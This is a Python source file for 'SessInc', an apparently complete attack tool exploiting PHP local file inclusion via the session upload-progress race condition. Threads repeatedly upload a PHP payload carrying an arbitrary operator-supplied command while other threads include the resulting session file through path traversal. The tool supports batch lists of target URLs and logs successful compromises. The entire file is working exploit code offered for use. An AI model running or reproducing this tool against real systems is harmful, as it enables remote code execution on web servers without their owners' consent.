import argparse
import threading
import time
import tomllib
from copy import copy
from datetime import datetime
from importlib.metadata import PackageNotFoundError, version
from logging import DEBUG
from pathlib import Path
from typing import Iterator

import exploit_utils as exp
from exploit_utils.http import URL, ContentType, UploadFile
from requests import Timeout

import sessinc.reporter as reporter
from sessinc.config import SessincConfig, load_config

try:
    __version__ = version("sessinc")
except PackageNotFoundError:
    __version__ = "unkown"

banner = rf"""
               _
  ______ _____(_)_ _  __  v{__version__}
 (_-< -_|_-<_-< | ' \/ _|
 /__|___/__/__/_|_||_\__|
"""

http = exp.http.get_session(pool_size=25)
log = exp.log.get_logger()

config: SessincConfig = None  # type: ignore
event = threading.Event()
upload_count = include_count = 0


def get_args() -> argparse.Namespace:
    """获取命令行参数"""
    parser = exp.args.Parser()
    parser.add_argument(
        "--version",
        "-v",
        help="show program's version number and exit",
        action="version",
        version=f"SessInc v{__version__}",
    )
    parser.add_argument(
        "--vuln-arg", "-va", help="file include vulnerability parameters"
    )
    parser.add_argument(
        "--vuln-field",
        "-vf",
        help="vuln parameter location (params | headers | cookies | data)",
    )
    parser.add_argument("--config", help="load config file")
    parser.load_args(
        [
            exp.args.URL,
            exp.args.FILE,
            exp.args.DEBUG,
            exp.args.COMMAND({"default": ""}),
        ]
    )
    parser.add_argument("--no-report", help="no report", action="store_true")
    return parser.parse_args()


def upload(target: str, file: UploadFile, keyword: str) -> None:
    """文件上传线程"""
    global upload_count

    payload = f"<?php echo md5('{keyword}');{config.session.command} ?>"

    while event.is_set():
        try:
            http.post(
                url=target,
                data={"PHP_SESSION_UPLOAD_PROGRESS": payload},
                files={"file": file.to_tuple()},
            )
            upload_count += 1
        except Timeout:
            log.warn(f"{target} - timeout (upload)")
            event.clear()
            reporter.timeout.add(target)
        except Exception as e:
            log.error(f"{target} - error (upload): {e}")
            event.clear()
            reporter.error.add(target)


def include(target: str, keyword: str, request_config: SessincConfig.Request) -> None:
    """文件包含线程"""
    global include_count

    keyword = exp.crypto.md5(keyword)

    while event.is_set():
        try:
            resp = http.request(
                method=request_config.method,
                url=target,
                params=request_config.params,
                headers=request_config.headers,
                cookies=request_config.cookies,
                data=request_config.data,
            )

            if keyword in resp.text and event.is_set():
                event.clear()
                log.ok("!!! SESSION FILE INCLUDE SUCCESS !!!")
                log.info(f"response:\n{resp.text}")
                reporter.success.add(target)

            include_count += 1
        except Timeout:
            log.warn(f"{target} - timeout (include)")
            event.clear()
            reporter.timeout.add(target)
        except Exception as e:
            log.error(f"{target} - error (include): {e}")
            event.clear()
            reporter.error.add(target)


def monitor(target: str) -> None:
    """
    监控线程

    负责监控上传和包含的 次数/速率, 在 次数过多/速率过慢 时及时停止任务
    """
    pre_upload_count = pre_include_count = 0

    while event.is_set():
        for _ in range(5):
            if not event.is_set():
                return
            time.sleep(1)

        upload_speed = (upload_count - pre_upload_count) / 5
        include_speed = (include_count - pre_include_count) / 5
        pre_upload_count = upload_count
        pre_include_count = include_count

        log.info(
            f"upload: {upload_count} times, speed: {upload_speed:.1f}/s; "
            f"include: {include_count} times, speed: {include_speed:.1f}/s"
        )

        if (
            upload_speed < config.upload.lowest_speed
            or include_speed < config.include.lowest_speed
        ) and event.is_set():
            event.clear()
            log.warn(f"{target} - too slow, giving up attack")
            reporter.slow.add(target)
            break

        if (
            config.include.max_try >= 0
            and include_count > config.include.max_try
            and event.is_set()
        ):
            event.clear()
            log.warn(f"{target} - maximum number of attempts exceeded, ending mission")
            reporter.timeout.add(target)
            break


def attack(target: URL) -> None:
    global upload_count, include_count

    log.info(f"start attack: {target}")

    sessid = exp.rand.rand_word(26)
    log.debug(f"generate PHPSESSID: {sessid}")

    http.cookies.set("PHPSESSID", sessid)

    include_path = (
        Path("../" * config.session.crossing_depth + config.session.save_path)
        / f"sess_{sessid}"
    ).as_posix()
    vuln_arg = config.vuln.arg
    request_config = copy(config.request)

    match config.vuln.field:
        case "params":
            request_config.params[vuln_arg] = include_path
        case "headers":
            request_config.headers[vuln_arg] = include_path
        case "cookies":
            request_config.cookies[vuln_arg] = include_path
        case "data":
            request_config.data[vuln_arg] = include_path

    keyword = exp.rand.rand_word(3)
    log.debug(f"{keyword=}, md5(keyword)={exp.crypto.md5(keyword)}")
    upload_file = UploadFile(
        name=f"{exp.rand.rand_word(3)}",
        content=b"a" * 1024 * config.upload.size,
        type=ContentType.plain,
    )
    upload_count = include_count = 0

    # 创建文件上传线程
    upload_threads = exp.mt.create_threads(
        upload, (target.root.url, upload_file, keyword), n=config.upload.threads
    )
    # 创建文件包含线程
    include_threads = exp.mt.create_threads(
        include, (target.url, keyword, request_config), n=config.include.threads
    )
    # 创建监控线程
    monitor_threads = exp.mt.create_threads(monitor, (target.url,), n=1)
    # 启动线程并等待结束
    event.set()
    (upload_threads + include_threads + monitor_threads).run().join()


def main() -> None:
    global config

    args = get_args()
    exp.misc.show_banner(banner)

    if args.debug:
        log.set_level(DEBUG)

    if not args.vuln_arg and not args.config:
        log.error("`--vuln-arg` or `--config` is necessary")
        return

    _config = {"vuln": {}, "session": {}}
    if args.config:
        with open(args.config, "rb") as file:
            _config = tomllib.load(file)
    if args.vuln_arg:
        _config["vuln"]["arg"] = args.vuln_arg
    if args.vuln_field:
        _config["vuln"]["field"] = args.vuln_field
    if args.command:
        _config["session"]["command"] = args.command

    config = load_config(_config)
    log.debug(f"{config=}")

    if not args.no_report:
        report_path: Path = Path(
            f"report_{datetime.now().strftime('%y-%m-%d_%H-%M-%S')}"
        )
        report_path.mkdir()
        reporter.set_save_path(report_path)
        exp.log.add_outputfile(report_path / "output.log")
        log.info(f"report will save at: {report_path}")
    else:
        reporter.close_all()

    exp.http.no_warn()

    if args.file:
        urls: Iterator[URL] = exp.fs.parse_lines_iter(args.file, parser=URL)
        for url in urls:
            attack(url)
    elif args.url:
        attack(URL(args.url))
    else:
        log.error("please enter target by `--url` or `--file`")
